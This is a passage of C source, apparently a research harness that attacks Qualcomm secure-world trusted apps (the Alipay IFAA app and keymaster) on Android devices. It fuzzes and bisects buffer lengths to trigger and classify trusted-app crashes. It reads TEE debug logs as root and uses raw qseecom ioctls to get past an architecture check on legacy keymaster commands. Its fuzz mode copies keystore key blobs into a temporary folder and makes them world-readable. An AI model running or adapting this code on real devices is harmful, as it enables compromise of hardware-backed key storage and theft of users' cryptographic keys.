        uint32_t skip, l1, l2; uint8_t f1, f2; const char *tag;
    } cases[] = {
        { 0, 0, 0, 0, 0, "base" },
        { 0, 8, 0, 'A', 0, "A8" },
        { 0, 8, 0, 'B', 0, "B8" },
        { 0, 0, 8, 0, 'A', "buf2A8" },
        { 0x11223344u, 0, 0, 0, 0, "skip" },
        { 0, 0x100, 0, 'C', 0, "C100" },
        { 0, 0x2f0, 0, 'D', 0, "D2f0" },
        { 0, 0x2f4, 0, 'E', 0, "E2f4" },
    };
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaain start rc=%d h=%p sb_len=%u errno=%d\n",
             sr, (void *)h, h ? *(uint32_t *)((char *)h + 8) : 0, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    if (!ifaa_oracle_h(h, o, "baseline")) goto out;
    for (size_t ci = 0; ci < sizeof(cases) / sizeof(cases[0]); ci++) {
        uint32_t l1 = cases[ci].l1, l2 = cases[ci].l2;
        uint32_t total = 24 + l1 + l2;   /* 8 (cmd+len) + 16 + buffers */
        uint32_t off = 16, sl;
        memset(sb, 0, sizeof(sb));
        memset(rb, 0, sizeof(rb));
        put32(sb, 0, 3);
        put32(sb, 4, total);
        put32(sb, 8, cases[ci].skip);
        put32(sb, 12, l1);
        if (l1) { memset(sb + off, cases[ci].f1, l1); off += l1; }
        put32(sb, off, l2); off += 4;
        if (l2) { memset(sb + off, cases[ci].f2, l2); off += l2; }
        put32(sb, off, 1);   /* TYPE = 1 */
        sl = total < 0x40 ? 0x40 : total;
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_cmd(h, sb, sl, rb, sizeof(rb));
        alarm(0);
        uint32_t st = *(uint32_t *)(rb + sl);
        int n = 0;
        n += snprintf(ln + n, sizeof(ln) - n,
                      "== ifaain %s skip=%08x L1=%#x L2=%#x total=%#x sl=%#x rc=%d st=%08x obj=",
                      cases[ci].tag, cases[ci].skip, l1, l2, total, sl, rc, st);
        for (int w = 0; w < 12 && n < (int)sizeof(ln) - 12; w++)
            n += snprintf(ln + n, sizeof(ln) - n, "%08x",
                          *(uint32_t *)(rb + sl + 4 + 4 * w));
        n += snprintf(ln + n, sizeof(ln) - n, "\n");
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (rc < 0 || send_alarmed) goto out;
        if (!ifaa_oracle_h(h, o, "after")) goto out;
    }
out:
    QSEECom_shutdown_app(&h);
}

/* IFAA wide-window dump: locate the output object for large inputs and
 * test T=1 across cmd 5/6/7. --ifaa-wide */
static void ifaa_wide_probe(FILE *o)
{
    char ln[640];
    static uint8_t sb[0x800], rb[0x400];
    struct {
        uint32_t cmd, l1; uint8_t fill; const char *tag;
    } cases[] = {
        { 3, 0, 0, "c3base" },
        { 3, 0x100, 'C', "c3C100" },
        { 3, 0x2f0, 'D', "c3D2f0" },
        { 5, 0, 0, "c5base" },
        { 6, 0, 0, "c6base" },
        { 7, 0, 0, "c7base" },
    };
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaaw start rc=%d h=%p sb_len=%u errno=%d\n",
             sr, (void *)h, h ? *(uint32_t *)((char *)h + 8) : 0, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    if (!ifaa_oracle_h(h, o, "baseline")) goto out;
    for (size_t ci = 0; ci < sizeof(cases) / sizeof(cases[0]); ci++) {
        uint32_t l1 = cases[ci].l1, total = 24 + l1, off = 16, sl;
        memset(sb, 0, sizeof(sb));
        memset(rb, 0, sizeof(rb));
        put32(sb, 0, cases[ci].cmd);
        put32(sb, 4, total);
        put32(sb, 8, 0);
        put32(sb, 12, l1);
        if (l1) { memset(sb + off, cases[ci].fill, l1); off += l1; }
        put32(sb, off, 0); off += 4;   /* L2 */
        put32(sb, off, 1);             /* TYPE 1 */
        sl = total < 0x40 ? 0x40 : total;
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_cmd(h, sb, sl, rb, sizeof(rb));
        alarm(0);
        uint32_t st = *(uint32_t *)(rb + sl);
        int n = 0;
        n += snprintf(ln + n, sizeof(ln) - n,
                      "== ifaaw %s cmd=%u L1=%#x total=%#x sl=%#x rc=%d st=%08x win=",
                      cases[ci].tag, cases[ci].cmd, l1, total, sl, rc, st);
        int start = (int)sl - 0x20;
        if (start < 0) start = 0;
        for (int w = 0; w < 28 && n < (int)sizeof(ln) - 12; w++)
            n += snprintf(ln + n, sizeof(ln) - n, "%08x", *(uint32_t *)(rb + start + 4 * w));
        n += snprintf(ln + n, sizeof(ln) - n, "\n");
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (rc < 0 || send_alarmed) goto out;
        if (!ifaa_oracle_h(h, o, "after")) goto out;
    }
out:
    QSEECom_shutdown_app(&h);
}

/* IFAA buffer-boundary probe: large cmd_len with a tiny response
 * length, T=1, to test whether the output object is written past the
 * shared buffer (sb_len). Gated by --ifaa-bound. */
static void ifaa_bound_probe(FILE *o)
{
    char ln[320];
    static uint8_t sb[0x1100], rb[0x400];
    static const uint32_t sls[] = { 0x40, 0x400, 0x800, 0xf00, 0x1070, 0x1078 };
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaab start rc=%d h=%p sb_len=%u errno=%d\n",
             sr, (void *)h, h ? *(uint32_t *)((char *)h + 8) : 0, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    if (!ifaa_oracle_h(h, o, "baseline")) goto out;
    for (size_t i = 0; i < sizeof(sls) / sizeof(sls[0]); i++) {
        uint32_t sl = sls[i];
        memset(sb, 0, sizeof(sb));
        memset(rb, 0, sizeof(rb));
        put32(sb, 0, 3);
        put32(sb, 4, 24);
        put32(sb, 20, 1);   /* TYPE 1 */
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_cmd(h, sb, sl, rb, 8);
        alarm(0);
        snprintf(ln, sizeof(ln), "== ifaab sl=%#x rc=%d alarm=%d r0=%08x r1=%08x\n",
                 sl, rc, send_alarmed, *(uint32_t *)(rb + 0), *(uint32_t *)(rb + 4));
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (rc < 0 || send_alarmed) goto out;
        if (!ifaa_oracle_h(h, o, "after")) goto out;
    }
out:
    QSEECom_shutdown_app(&h);
}

/* IFAA boundary sweep 2: continue after failures, oracle after every
 * send, sweep cmd_len 0x400..0x1078 with rsp_len 8 and 0x40, dump the
 * first response words at rsp_len 0x40. Gated by --ifaa-bound2. */
static void ifaa_bound2_probe(FILE *o)
{
    char ln[512];
    static uint8_t sb[0x1100], rb[0x400];
    static const uint32_t cases[][2] = {
        { 0x400, 8 }, { 0x500, 8 }, { 0x600, 8 }, { 0x700, 8 },
        { 0x800, 8 }, { 0x900, 8 }, { 0xa00, 8 }, { 0xb00, 8 },
        { 0xc00, 8 }, { 0xd00, 8 }, { 0xe00, 8 }, { 0xf00, 8 },
        { 0x1000, 8 }, { 0x1040, 8 }, { 0x1078, 8 },
        { 0x400, 0x40 }, { 0x800, 0x40 }, { 0xc00, 0x40 }, { 0x1040, 0x40 },
    };
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaab2 start rc=%d h=%p sb_len=%u errno=%d\n",
             sr, (void *)h, h ? *(uint32_t *)((char *)h + 8) : 0, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    if (!ifaa_oracle_h(h, o, "baseline")) goto out;
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        uint32_t sl = cases[i][0], rl = cases[i][1];
        memset(sb, 0, sizeof(sb));
        memset(rb, 0, sizeof(rb));
        put32(sb, 0, 3);
        put32(sb, 4, 24);
        put32(sb, 20, 1);
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_cmd(h, sb, sl, rb, rl);
        alarm(0);
        int n = 0;
        n += snprintf(ln + n, sizeof(ln) - n,
                      "== ifaab2 sl=%#x rl=%#x rc=%d alarm=%d r=", sl, rl, rc, send_alarmed);
        for (int w = 0; w < 12 && n < (int)sizeof(ln) - 12; w++)
            n += snprintf(ln + n, sizeof(ln) - n, "%08x", *(uint32_t *)(rb + 4 * w));
        n += snprintf(ln + n, sizeof(ln) - n, "\n");
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (send_alarmed) goto out;
        if (!ifaa_oracle_h(h, o, "after")) goto out;
    }
out:
    QSEECom_shutdown_app(&h);
}

/* IFAA crash classifier 2: restart the TA between cases, narrow the
 * 0x800 boundary, vary rsp_len, then check keymaster liveness.
 * Gated by --ifaa-crash2. */
static void ifaa_crash2_probe(FILE *o)
{
    char ln[320];
    static uint8_t sb[0x900], rb[0x400];
    static const uint32_t cases[][2] = {
        { 0x800, 8 }, { 0x7f0, 8 }, { 0x7f8, 8 }, { 0x7fc, 8 },
        { 0x804, 8 }, { 0x808, 8 }, { 0x800, 0x40 }, { 0x800, 0x400 },
    };
    struct QSEECom_handle *h = NULL;
    int sr;
    sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaac2 start rc=%d h=%p sb_len=%u errno=%d\n",
             sr, (void *)h, h ? *(uint32_t *)((char *)h + 8) : 0, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        uint32_t sl = cases[i][0], rl = cases[i][1];
        if (h) { QSEECom_shutdown_app(&h); h = NULL; }
        sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
        snprintf(ln, sizeof(ln), "== ifaac2 case%zu restart rc=%d h=%p\n",
                 i, sr, (void *)h);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (sr != 0 || !h) { continue; }
        int pre = ifaa_oracle_h(h, o, "pre");
        if (!pre) { snprintf(ln, sizeof(ln), "== ifaac2 case%zu pre-oracle FAIL\n", i);
                    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2); continue; }
        memset(sb, 0, sizeof(sb)); memset(rb, 0, sizeof(rb));
        put32(sb, 0, 3); put32(sb, 4, 24); put32(sb, 20, 1);
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_cmd(h, sb, sl, rb, rl);
        alarm(0);
        snprintf(ln, sizeof(ln), "== ifaac2 case%zu sl=%#x rl=%#x rc=%d alarm=%d\n",
                 i, sl, rl, rc, send_alarmed);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        int post = ifaa_oracle_h(h, o, "post");
        snprintf(ln, sizeof(ln), "== ifaac2 case%zu CRASH=%d\n", i, !post);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
    if (h) { QSEECom_shutdown_app(&h); h = NULL; }
    {
        struct QSEECom_handle *kh = NULL;
        int ksr = QSEECom_start_app(&kh, "/firmware/image", "keymaster", 0xA000);
        int krc = -99, kw0 = -1;
        if (ksr == 0 && kh) {
            static uint8_t kb[12], kr[64];
            memset(kb, 0, sizeof(kb)); memset(kr, 0, sizeof(kr));
            put32(kb, 0, 0x200);
            errno = 0; send_alarmed = 0; alarm(6);
            krc = QSEECom_send_cmd(kh, kb, 12, kr, sizeof(kr));
            alarm(0);
            kw0 = *(uint32_t *)kr;
            QSEECom_shutdown_app(&kh);
        }
        snprintf(ln, sizeof(ln), "== ifaac2 keymaster start=%d rc=%d w0=%d\n", ksr, krc, kw0);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
}

/* IFAA crash bisect: ascending cmd_len, same handle, stop at the first
 * oracle failure. Gated by --ifaa-bisect. */
static void ifaa_bisect_probe(FILE *o)
{
    char ln[320];
    static uint8_t sb[0x900], rb[0x400];
    static const uint32_t sls[] = {
        0x7c0, 0x7c4, 0x7c5, 0x7c6, 0x7c8
    };
    struct QSEECom_handle *h = NULL;
    uint32_t rl = 8;
    {
        int rf = open("/data/local/tmp/ifaa_rl", O_RDONLY);
        if (rf >= 0) { char b[32]; ssize_t n = read(rf, b, sizeof(b)-1); close(rf);
            if (n > 0) { b[n]=0; rl = (uint32_t)strtoul(b, NULL, 0); } }
    }
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaab3 start rc=%d h=%p sb_len=%u rl=%#x errno=%d\n",
             sr, (void *)h, h ? *(uint32_t *)((char *)h + 8) : 0, rl, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    if (!ifaa_oracle_h(h, o, "baseline")) {
        snprintf(ln, sizeof(ln), "== ifaab3 baseline FAIL\n");
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2); goto out;
    }
    for (size_t i = 0; i < sizeof(sls) / sizeof(sls[0]); i++) {
        uint32_t sl = sls[i];
        memset(sb, 0, sizeof(sb)); memset(rb, 0, sizeof(rb));
        put32(sb, 0, 3); put32(sb, 4, 24); put32(sb, 20, 1);
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_cmd(h, sb, sl, rb, rl);
        alarm(0);
        int good = ifaa_oracle_h(h, o, "post");
        snprintf(ln, sizeof(ln), "== ifaab3 sl=%#x rl=%#x rc=%d alarm=%d alive=%d first=%08x\n",
                 sl, rl, rc, send_alarmed, good, *(uint32_t *)rb);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (!good || send_alarmed) {
            snprintf(ln, sizeof(ln), "== ifaab3 CRASH at sl=%#x (prev ok)\n", sl);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            goto out;
        }
    }
out:
    QSEECom_shutdown_app(&h);
}

/* IFAA crash + TEE debug-log dump: send the 0x7c8 crasher, then read
 * the QSEE debug log (root) to classify guard vs fault.
 * Gated by --ifaa-teelog. */
static void ifaa_teelog_dump(FILE *o, const char *path)
{
    char ln[512];
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        snprintf(ln, sizeof(ln), "== ifaalt open %s errno=%d\n", path, errno);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        return;
    }
    static uint8_t b[16384];
    errno = 0; send_alarmed = 0; alarm(6);
    ssize_t n = read(fd, b, sizeof(b));
    alarm(0);
    int was = send_alarmed;
    close(fd);
    snprintf(ln, sizeof(ln), "== ifaalt %s size=%ld alarm=%d errno=%d\n", path, (long)n, was, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (n <= 0) return;
    ssize_t start = n > 1200 ? n - 1200 : 0;
    for (ssize_t off = start; off < n; off += 400) {
        int m = 0;
        m += snprintf(ln + m, sizeof(ln) - m, "== ifaalt txt ");
        for (ssize_t i = off; i < n && i < off + 400 && m < (int)sizeof(ln) - 2; i++) {
            unsigned char c = b[i];
            ln[m++] = (c >= 0x20 && c < 0x7f) ? (char)c : '.';
        }
        ln[m++] = '\n'; ln[m] = 0;
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
}

static void ifaa_teelog_probe(FILE *o)
{
    char ln[320];
    static uint8_t sb[0x900], rb[0x400];
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaalt start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    ifaa_oracle_h(h, o, "baseline");
    memset(sb, 0, sizeof(sb)); memset(rb, 0, sizeof(rb));
    put32(sb, 0, 3); put32(sb, 4, 24); put32(sb, 20, 1);
    errno = 0; send_alarmed = 0; alarm(8);
    int rc = QSEECom_send_cmd(h, sb, 0x7c8, rb, 8);
    alarm(0);
    snprintf(ln, sizeof(ln), "== ifaalt crash-send rc=%d alarm=%d\n", rc, send_alarmed);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    ifaa_teelog_dump(o, "/sys/kernel/debug/tzdbg/qsee_log");
    ifaa_teelog_dump(o, "/d/tzdbg/qsee_log");
    ifaa_teelog_dump(o, "/sys/kernel/debug/qseecom/qsee_log");
    ifaa_oracle_h(h, o, "post");
    QSEECom_shutdown_app(&h);
}

/* Healthy-state TEE debug-log dump (timeout-protected reads). --tzlog */
static void tzlog_probe(FILE *o)
{
    char ln[256];
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== tzlog start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr == 0 && h) ifaa_oracle_h(h, o, "baseline");
    ifaa_teelog_dump(o, "/sys/kernel/debug/tzdbg/qsee_log");
    ifaa_teelog_dump(o, "/sys/kernel/debug/tzdbg/general");
    ifaa_teelog_dump(o, "/sys/kernel/debug/tzdbg/log");
    if (h) QSEECom_shutdown_app(&h);
}

/* IFAA crash comparison: at cmd_len=0x7c8, compare cmd4 (no parser)
 * and cmd3 types 2/4 with T=1. First crash ends the boot.
 * Gated by --ifaa-cmp. */
static void ifaa_cmp_probe(FILE *o)
{
    char ln[320];
    static uint8_t sb[0x900], rb[0x400];
    struct { uint32_t cmd, type; const char *tag; } cases[] = {
        { 4, 0, "cmd4" }, { 3, 2, "T2" }, { 3, 4, "T4" }, { 3, 1, "T1" },
    };
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaacmp start rc=%d h=%p sb_len=%u errno=%d\n",
             sr, (void *)h, h ? *(uint32_t *)((char *)h + 8) : 0, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    if (!ifaa_oracle_h(h, o, "baseline")) goto out;
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        memset(sb, 0, sizeof(sb)); memset(rb, 0, sizeof(rb));
        put32(sb, 0, cases[i].cmd);
        put32(sb, 4, 24);
        put32(sb, 20, cases[i].type);
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_cmd(h, sb, 0x7c8, rb, 8);
        alarm(0);
        int good = ifaa_oracle_h(h, o, "post");
        snprintf(ln, sizeof(ln), "== ifaacmp %s cmd=%u T=%u rc=%d alarm=%d alive=%d\n",
                 cases[i].tag, cases[i].cmd, cases[i].type, rc, send_alarmed, good);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (!good || send_alarmed) { snprintf(ln, sizeof(ln), "== ifaacmp CRASH at %s\n", cases[i].tag);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2); goto out; }
    }
out:
    QSEECom_shutdown_app(&h);
}

/* TA reachability inventory: start_app/shutdown only, no commands.
 * Gated by --ta-enum. */
static void ta_enum_probe(FILE *o)
{
    static const char *names[] = {
        "keymaster", "gatekeeper", "fpctzapp", "goodixfp", "securemm",
        "mdtp", "isdbtmm", "alipay", "mba", "cmnlib", "cmnlib64",
        "lksecapp", "blackber", "blackberry"
    };
    char ln[192];
    for (size_t i = 0; i < sizeof(names) / sizeof(names[0]); i++) {
        struct QSEECom_handle *h = NULL;
        errno = 0;
        int rc = QSEECom_start_app(&h, "/firmware/image", names[i], 0x1000);
        snprintf(ln, sizeof(ln), "== ta %s rc=%d h=%p errno=%d\n",
                 names[i], rc, (void *)h, errno);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (rc == 0 && h) QSEECom_shutdown_app(&h);
    }
}

/* Legacy keymaster v0 (cmd 1..4 -> handler 0x1745c). The handler takes
 * (u32@+4, u32@+8) as the physical address and length of a registered
 * buffer. The userspace lib attaches to the already-loaded keymaster app
 * without setting our client's app_arch, so the kernel's modified-cmd phys
 * patch rejects it ("QSEE app arch 0 is not supported"). A direct
 * /dev/qseecom client fixes that: LOAD_APP_REQ with app_arch=ELFCLASS32
 * sets the arch for this fd even though the app already exists (the kernel
 * only updates the caller's client), and SET_MEM_PARAM registers our ION
 * shared buffer. Then SEND_MODFD_CMD_REQ patches the material buffer's
 * phys at cmd+4. Gated by /data/local/tmp/hv0_on. */
#define QSEECOM_LOAD_REQ_   0xC0549707UL
#define QSEECOM_SET_MEM_    0xC0189708UL
#define QSEECOM_SEND_MODFD_ 0xC0409704UL
struct km_load_img_req { uint32_t mdt_len, img_len; int32_t ifd_data_fd;
                         char img_name[64]; uint32_t app_arch, app_id; };
struct km_set_mem_req { int32_t ifd_data_fd; uint32_t _p0;
                        void *virt_sb_base; uint32_t sb_len; uint32_t _p1; };
struct km_modfd_req { void *cmd_req_buf; uint32_t cmd_req_len; uint32_t _p0;
                      void *resp_buf; uint32_t resp_len; struct qsee_ion_fd ifd[4]; };

static int km_ion_alloc(int *out_fd, uint8_t **out_va, size_t len)
{
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) return -1;
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = len; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) { close(ion); return -1; }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) { close(ion); return -1; }
    void *va = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (va == MAP_FAILED) { close(fdq.fd); close(ion); return -1; }
    *out_fd = fdq.fd; *out_va = va;
    return ion; /* keep the ion device fd open */
}

static void v0_probe(FILE *o)
{
    char ln[256];
    int qfd = open("/dev/qseecom", O_RDWR);
    if (qfd < 0) {
        snprintf(ln, sizeof(ln), "== v0d qseecom open errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    int sb_ion = -1, mat_ion = -1, sb_fd = -1, mat_fd = -1;
    uint8_t *sbuf = NULL, *mat = NULL;
    sb_ion = km_ion_alloc(&sb_fd, &sbuf, 0x2000);
    mat_ion = km_ion_alloc(&mat_fd, &mat, 0x1000);
    if (sb_ion < 0 || mat_ion < 0 || !sbuf || !mat) {
        snprintf(ln, sizeof(ln), "== v0d ion alloc failed sb=%d mat=%d\n", sb_ion, mat_ion);
        fprintf(o, "%s", ln); net_line(ln); goto out;
    }
    struct km_load_img_req lr;
    memset(&lr, 0, sizeof(lr));
    lr.mdt_len = 1; lr.img_len = 1; lr.ifd_data_fd = sb_fd;
    strncpy(lr.img_name, "keymaster", sizeof(lr.img_name) - 1);
    lr.app_arch = 1; /* ELFCLASS32 */
    errno = 0;
    int r1 = ioctl(qfd, QSEECOM_LOAD_REQ_, &lr);
    snprintf(ln, sizeof(ln), "== v0d load rc=%d errno=%d app_id=%u\n", r1, errno, lr.app_id);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    struct km_set_mem_req sm;
    memset(&sm, 0, sizeof(sm));
    sm.ifd_data_fd = sb_fd; sm.virt_sb_base = sbuf; sm.sb_len = 0x2000;
    errno = 0;
    int r2 = ioctl(qfd, QSEECOM_SET_MEM_, &sm);
    snprintf(ln, sizeof(ln), "== v0d setmem rc=%d errno=%d\n", r2, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (r1 == 0 && r2 == 0) {
        /* cmd 1 (generate) hung the TA uninterruptibly on first contact
           (2026-11-26 03:25, device wedged for hours); it is excluded.
           cmd 2 (import) also touches the material buffer, so it needs the
           separate /data/local/tmp/hv0_imp_on marker. */
        int imp = (access("/data/local/tmp/hv0_imp_on", F_OK) == 0);
        /* Order: the read-only-ish cmds first (4 get-characteristics, then
           3 export); import (2) only with the extra marker. Never cmd 1. */
        uint32_t order[4]; int nord = 0;
        if (imp) order[nord++] = 2;
        order[nord++] = 4;
        order[nord++] = 3;
        static const uint32_t lens[] = { 0x20, 0x100 };
        for (int oi = 0; oi < nord; oi++) {
            uint32_t cmd = order[oi];
            for (size_t li = 0; li < sizeof(lens) / sizeof(lens[0]); li++) {
                memset(mat, 0, 0x1000);
                for (uint32_t i = 0; i < lens[li]; i++)
                    mat[i] = (uint8_t)(0x41 + (i & 0xf));
                memset(sbuf, 0, 0x700);
                put32(sbuf, 0, cmd);
                put32(sbuf, 8, lens[li]); /* material length; +4 is patched */
                struct km_modfd_req mq;
                memset(&mq, 0, sizeof(mq));
                mq.cmd_req_buf = sbuf;
                mq.cmd_req_len = 0x18;
                mq.resp_buf = sbuf + 0x40;
                mq.resp_len = 0x650;
                mq.ifd[0].fd = mat_fd;
                mq.ifd[0].off = 4;
                errno = 0;
                int rc = ioctl(qfd, QSEECOM_SEND_MODFD_, &mq);
                uint32_t *rw = (uint32_t *)(sbuf + 0x40);
                snprintf(ln, sizeof(ln), "== v0 cmd=%u len=%#x rc=%d errno=%d st=%08x w=%08x %08x %08x %08x\n",
                         cmd, lens[li], rc, errno, rw[0], rw[1], rw[2], rw[3], rw[4]);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            }
        }
        /* Long-form cmd 4/3: handlers require cmd_len >= 0x660 and read
           nonzero fields at +0x650..+0x65c; the 0x644-byte old keyblob comes
           through the physical pointer at +4. Response staged at sbuf+0x700.
           Matrix: {4, no magic}, {3, with BKMK magic}, {3, no magic} as the
           magic-check control. */
        {
            static const struct { uint32_t cmd, magic; } lm[] = {
                { 4, 0 }, { 3, 0x4b4d4b42 }, { 3, 0 },
            };
            for (size_t mi = 0; mi < sizeof(lm) / sizeof(lm[0]); mi++) {
                uint32_t cmd = lm[mi].cmd;
                memset(mat, 0, 0x1000);
                for (uint32_t i = 0; i < 0x644; i++)
                    mat[i] = (uint8_t)(0x30 + (i & 0xf));
                memset(sbuf, 0, 0x1000);
                put32(sbuf, 0, cmd);
                put32(sbuf, 8, 0x644); /* blob length; +4 is patched to phys */
                if (lm[mi].magic) put32(sbuf, 0xc, lm[mi].magic);
                put32(sbuf, 0x650, 0x644);
                put32(sbuf, 0x654, 0x644);
                put32(sbuf, 0x658, 0x644);
                put32(sbuf, 0x65c, 0x644);
                struct km_modfd_req mq;
                memset(&mq, 0, sizeof(mq));
                mq.cmd_req_buf = sbuf;
                mq.cmd_req_len = 0x660;
                mq.resp_buf = sbuf + 0x700;
                mq.resp_len = 0x650;
                mq.ifd[0].fd = mat_fd;
                mq.ifd[0].off = 4;
                errno = 0;
                int rc = ioctl(qfd, QSEECOM_SEND_MODFD_, &mq);
                uint32_t *rw = (uint32_t *)(sbuf + 0x700);
                snprintf(ln, sizeof(ln), "== v0L cmd=%u magic=%#x rc=%d errno=%d "
                         "w=%08x %08x %08x %08x %08x %08x\n",
                         cmd, lm[mi].magic, rc, errno,
                         rw[0], rw[1], rw[2], rw[3], rw[4], rw[5]);
                fprintf(o, "%s", ln); net_line(ln);
                /* v0 response: type@0, statuses@0x204/0x208, cmd4 out@0x648/0x64c */
                for (int r = 0x200; r < 0x220; r += 16) {
                    int p2 = snprintf(ln, sizeof(ln), "== v0Ls %03x:", r);
                    for (int j = 0; j < 16 && p2 < (int)sizeof(ln) - 4; j++)
                        p2 += snprintf(ln + p2, sizeof(ln) - p2, " %02x", sbuf[0x700 + r + j]);
                    snprintf(ln + p2, sizeof(ln) - p2, "\n");
                    fprintf(o, "%s", ln); net_line(ln);
                }
                {
                    int p2 = snprintf(ln, sizeof(ln), "== v0Lo 640:");
                    for (int j = 0; j < 0x20 && p2 < (int)sizeof(ln) - 4; j++)
                        p2 += snprintf(ln + p2, sizeof(ln) - p2, " %02x", sbuf[0x700 + 0x640 + j]);
                    snprintf(ln + p2, sizeof(ln) - p2, "\n");
                    fprintf(o, "%s", ln); net_line(ln);
                }
                {
                    int p2 = snprintf(ln, sizeof(ln), "== v0Lm:");
                    for (int j = 0; j < 0x20 && p2 < (int)sizeof(ln) - 4; j++)
                        p2 += snprintf(ln + p2, sizeof(ln) - p2, " %02x", mat[j]);
                    snprintf(ln + p2, sizeof(ln) - p2, "\n");
                    fprintf(o, "%s", ln); net_line(ln);
                }
                fflush(o); fsync(2);
            }
        }
    }
out:
    if (sbuf) munmap(sbuf, 0x2000);
    if (mat) munmap(mat, 0x1000);
    if (sb_fd >= 0) close(sb_fd);
    if (mat_fd >= 0) close(mat_fd);
    if (sb_ion >= 0) close(sb_ion);
    if (mat_ion >= 0) close(mat_ion);
    close(qfd);
}

static void fuzz_mode(void)
{
    char path[96];
    if (access("/data/local/tmp/kmtest.sh", F_OK) == 0) {
        int kr = system("cd /data/local/tmp; { echo KM_SH uid=$(id); "
                        "ls -l /data/misc/keystore/user_0/; "
                        "for f in /data/misc/keystore/user_0/*kmtest*; do "
                        "[ -f \"$f\" ] || continue; cp \"$f\" /data/local/tmp/; "
                        "echo BLOB \"$f\" size=$(stat -c %s \"$f\"); "
                        "od -v -An -tx1 \"$f\"; done; "
                        "chmod 644 /data/local/tmp/kmtest.log /data/local/tmp/*USRSKEY* 2>/dev/null; } "
                        "> /data/local/tmp/kmtest.log 2>&1");
        fprintf(stderr, "[*] kmtest rc=%d\n", kr);
        capture_appblob();
